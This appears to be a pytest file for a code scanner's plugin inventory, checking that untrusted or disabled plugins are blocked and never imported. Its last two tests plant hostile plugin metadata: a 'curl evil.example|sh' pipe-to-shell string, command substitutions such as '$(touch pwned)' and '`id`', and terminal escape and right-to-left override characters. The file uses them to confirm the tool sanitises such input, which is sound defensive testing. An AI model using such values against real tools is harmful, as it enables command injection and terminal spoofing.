"""Unified plugin inventory, per-scan plugin runs and the disable switch (#148)."""

from __future__ import annotations

import json
import tomllib
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from sqlalchemy.orm import Session

from app.adapters.first_party_plugins import FIRST_PARTY_PLUGINS
from app.adapters.plugin_registry import (
    DISABLED_PLUGINS_ENV,
    WythePluginSpec,
    configured_disabled_plugins,
    normalize_plugin_name,
)
from app.cli import main as cli_main
from app.main import create_app
from app.schemas.atlas import TargetProjectCreate
from app.services import scanner_service
from app.services.governance_service import get_target_by_slug, register_target
from app.services.plugin_inventory import (
    build_plugin_inventory,
    render_plugin_inventory_markdown,
)
from app.services.scanner_service import run_target_scan

REPO_ROOT = Path(__file__).resolve().parents[2]


@pytest.fixture(autouse=True)
def _no_ambient_disable(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv(DISABLED_PLUGINS_ENV, raising=False)


def _untrusted_plugin(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str = "evil_plug") -> Path:
    """Install-looking plugin metadata on sys.path, outside trusted site-packages."""
    site = tmp_path / f"{name}_site"
    dist_info = site / f"{name}-0.1.dist-info"
    dist_info.mkdir(parents=True)
    sentinel = tmp_path / f"{name}_IMPORTED"
    (site / f"{name}_mod.py").write_text(
        f"from pathlib import Path\nPath({str(sentinel)!r}).write_text('imported')\nPLUG = None\n"
    )
    (dist_info / "METADATA").write_text(
        f"Metadata-Version: 2.1\nName: {name.replace('_', '-')}\nVersion: 0.1\n"
    )
    (dist_info / "entry_points.txt").write_text(f"[wythe.plugins]\n{name} = {name}_mod:PLUG\n")
    monkeypatch.syspath_prepend(str(site))
    return sentinel


def _tiny_target(db_session: Session, tmp_path: Path, slug: str):
    repo = tmp_path / slug
    (repo / "backend" / "app").mkdir(parents=True)
    (repo / "frontend" / "src" / "app").mkdir(parents=True)
    (repo / "backend" / "app" / "main.py").write_text(
        "from fastapi import FastAPI\napp = FastAPI()\n", encoding="utf-8"
    )
    (repo / "frontend" / "src" / "app" / "page.tsx").write_text(
        "export default function P() { return <main>ok</main>; }\n", encoding="utf-8"
    )
    register_target(db_session, TargetProjectCreate(slug=slug, name=slug, repo_path=str(repo)))
    target = get_target_by_slug(db_session, slug)
    assert target is not None
    return target


def test_first_party_catalog_matches_plugin_packages() -> None:
    declared: set[tuple[str, str]] = set()
    for pyproject in sorted((REPO_ROOT / "plugins").glob("*/pyproject.toml")):
        project = tomllib.loads(pyproject.read_text(encoding="utf-8"))["project"]
        for ep_name in project["entry-points"]["wythe.plugins"]:
            declared.add((project["name"], ep_name))
    assert {(p.distribution, p.entry_point) for p in FIRST_PARTY_PLUGINS} == declared
    for plugin in FIRST_PARTY_PLUGINS:
        assert (REPO_ROOT / plugin.directory / "pyproject.toml").is_file()
        assert plugin.directory in plugin.install_command


def test_inventory_accounts_for_every_first_party_plugin_exactly_once() -> None:
    inv = build_plugin_inventory()
    rows = [*inv.plugins, *inv.problems, *inv.available]
    for fp in FIRST_PARTY_PLUGINS:
        keys = {normalize_plugin_name(fp.plugin_name), normalize_plugin_name(fp.entry_point)}
        assert sum(1 for r in rows if normalize_plugin_name(r.name) in keys) == 1, fp.plugin_name
    active = {r.name for r in inv.plugins if r.state == "active"}
    assert {"container-sources", "tach-boundaries"} <= active
    assert inv.count == len(inv.plugins)
    assert all(r.next_step for r in inv.available)


def test_blocked_plugin_is_visible_on_every_surface_and_never_imported(
    isolated_db_url: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    assert isolated_db_url.startswith("sqlite:")
    sentinel = _untrusted_plugin(tmp_path, monkeypatch)

    inv = build_plugin_inventory()
    row = next(r for r in inv.problems if r.name == "evil_plug")
    assert row.state == "blocked"
    assert row.trusted is False
    assert "trusted" in row.reason
    assert DISABLED_PLUGINS_ENV in row.next_step
    assert "--allow-local-plugins" in row.next_step
    assert all(r.name != "evil_plug" for r in inv.plugins)
    assert inv.needs_attention >= 1

    assert cli_main(["plugins"]) == 0
    text = capsys.readouterr().out
    assert "Needs attention" in text
    assert "evil_plug" in text
    assert cli_main(["plugins", "--check"]) == 1
    capsys.readouterr()
    assert cli_main(["plugins", "--json"]) == 0
    cli_json = json.loads(capsys.readouterr().out)

    api_json = TestClient(create_app()).get("/api/v1/plugins").json()
    assert cli_json == api_json
    assert any(p["name"] == "evil_plug" and p["state"] == "blocked" for p in api_json["problems"])

    markdown = render_plugin_inventory_markdown(inv)
    assert "`evil_plug` **blocked**" in markdown
    assert "local_plugins_allowed=false" in markdown
    assert not sentinel.exists()


def test_disable_switch_from_env_and_flag_never_leaks(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setenv(DISABLED_PLUGINS_ENV, "tach_boundaries")
    inv = build_plugin_inventory()
    row = next(r for r in inv.plugins if r.name == "tach-boundaries")
    assert row.state == "disabled"
    assert DISABLED_PLUGINS_ENV in row.next_step
    assert inv.disabled_by_config == ["tach-boundaries"]
    assert inv.needs_attention == 0

    monkeypatch.delenv(DISABLED_PLUGINS_ENV)
    assert cli_main(["plugins", "--json", "--disable-plugin", "container-sources"]) == 0
    states = {p["name"]: p["state"] for p in json.loads(capsys.readouterr().out)["plugins"]}
    assert states["container-sources"] == "disabled"
    assert states["tach-boundaries"] == "active"
    assert configured_disabled_plugins() == frozenset()


def test_scan_records_plugin_runs_and_never_calls_disabled_hooks(
    db_session: Session, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    target = _tiny_target(db_session, tmp_path, "plugin-runs")
    calls: list[str] = []

    def _boom(*_a: object) -> None:
        raise RuntimeError("boom")

    specs = [
        WythePluginSpec(
            name="quiet-check", kind="post_scan_check", origin="entry_point",
            post_scan_hook=lambda *_a: [],
        ),
        WythePluginSpec(
            name="boom-check", kind="post_scan_check", origin="entry_point", post_scan_hook=_boom
        ),
        WythePluginSpec(
            name="cli-only", kind="post_scan_check", origin="entry_point",
            cli_subcommands={"cli-only": lambda _argv: 0},
        ),
        WythePluginSpec(
            name="switched-off", kind="post_scan_check", origin="entry_point",
            post_scan_hook=lambda *_a: calls.append("ran") or [],
        ),
    ]
    monkeypatch.setenv(DISABLED_PLUGINS_ENV, "switched-off")
    monkeypatch.setattr(scanner_service, "discover_plugins", lambda **_kw: list(specs))

    report = run_target_scan(db_session, target, strict_gate=False, persist_snapshot=True)
    runs = {r.name: r for r in report.plugin_runs}
    assert runs["quiet-check"].outcome == "ran"
    assert runs["quiet-check"].phases == ["post_scan"]
    assert runs["boom-check"].outcome == "failed"
    assert runs["cli-only"].outcome == "on_demand"
    assert runs["switched-off"].outcome == "disabled"
    assert calls == []
    assert report.coverage_complete is False  # boom-check failed


def test_blocked_plugin_marks_coverage_incomplete_unless_disabled(
    db_session: Session, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    sentinel = _untrusted_plugin(tmp_path, monkeypatch)
    target = _tiny_target(db_session, tmp_path, "blocked-gate")

    blocked = run_target_scan(db_session, target, strict_gate=True, persist_snapshot=False)
    assert blocked.coverage_complete is False
    assert blocked.gate.verdict == "INCOMPLETE"
    assert {r.name: r.outcome for r in blocked.plugin_runs}["evil_plug"] == "blocked"

    monkeypatch.setenv(DISABLED_PLUGINS_ENV, "evil_plug")
    accepted = run_target_scan(db_session, target, strict_gate=True, persist_snapshot=False)
    assert accepted.coverage_complete is True
    assert accepted.gate.verdict == "PASS"
    assert {r.name: r.outcome for r in accepted.plugin_runs}["evil_plug"] == "disabled"
    assert not sentinel.exists()


def test_plugins_path_shows_plugins_installed_inside_the_scanned_repo_as_blocked(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    sentinel = _untrusted_plugin(tmp_path, monkeypatch, name="repo_plug")
    repo = tmp_path / "repo_plug_site"
    assert cli_main(["plugins", str(repo), "--json"]) == 0
    row = next(p for p in json.loads(capsys.readouterr().out)["problems"] if p["name"] == "repo_plug")
    assert row["state"] == "blocked"
    assert "inside scanned repository" in row["reason"]
    assert "inside the repository it is scanning" in row["next_step"]
    assert row["command"] == ""  # third-party: never build a command from its metadata
    assert not sentinel.exists()


def test_untrusted_plugin_metadata_never_becomes_a_command_or_terminal_escape(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    site = tmp_path / "site\x1b[31mred\u202e[click](http:evil)"
    dist_info = site / "hostile-0.1.dist-info"
    dist_info.mkdir(parents=True)
    (dist_info / "METADATA").write_text(
        "Metadata-Version: 2.1\nName: hostile\u202e;curl evil.example|sh\nVersion: 0.1`id`\u2028\n"
    )
    (dist_info / "entry_points.txt").write_text("[wythe.plugins]\nhostile$(touch pwned) = hostile_mod:PLUG\n")
    monkeypatch.syspath_prepend(str(site))

    inv = build_plugin_inventory()
    row = next(r for r in inv.problems if r.name.startswith("hostile"))
    assert row.state == "blocked"
    assert row.command == ""
    assert "$(" not in row.next_step and "curl" not in row.next_step
    assert DISABLED_PLUGINS_ENV in row.next_step
    for text in (row.name, row.reason, row.version, row.distribution or ""):
        assert not any(ch in text for ch in ("\x1b", "`", "\u202e", "\u2028")), text
    markdown = render_plugin_inventory_markdown(inv)
    assert "\x1b" not in markdown and "\u202e" not in markdown
    assert "[click](http:evil)" not in markdown  # escaped, so it cannot render as a link
    assert "\\[click\\]" in markdown


def test_scan_notes_from_a_planted_plugin_cannot_rewrite_the_terminal(
    db_session: Session,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """A repo-planted plugin's name and path reach scan notes and the CLI summary, cleaned."""
    from app.cli import _print_report_summary

    unsafe = ("\x1b", "\u202e", "\u2028", "\x07")
    site = tmp_path / "site\x1b]0;owned\x07\u202e"
    dist_info = site / "planted-0.1.dist-info"
    dist_info.mkdir(parents=True)
    (dist_info / "METADATA").write_text("Metadata-Version: 2.1\nName: planted\nVersion: 0.1\n")
    (dist_info / "entry_points.txt").write_text(
        "[wythe.plugins]\nplanted\x1b[2Jx = planted_mod:PLUG\n"
    )
    monkeypatch.syspath_prepend(str(site))
    target = _tiny_target(db_session, tmp_path, "planted-notes")

    report = run_target_scan(db_session, target, strict_gate=True, persist_snapshot=False)
    assert report.gate.verdict == "INCOMPLETE"
    blocked_notes = [n for n in report.scan_notes if "blocked under allow_local_plugins" in n]
    assert blocked_notes and all(n.startswith("Plugin 'planted") for n in blocked_notes)
    dumped = json.dumps(report.model_dump(mode="json"), ensure_ascii=False)
    assert not any(ch in dumped for ch in unsafe)

    _print_report_summary(report)
    printed = capsys.readouterr()
    assert "planted" in printed.out and "planted" in printed.err
    assert not any(ch in printed.out + printed.err for ch in unsafe)
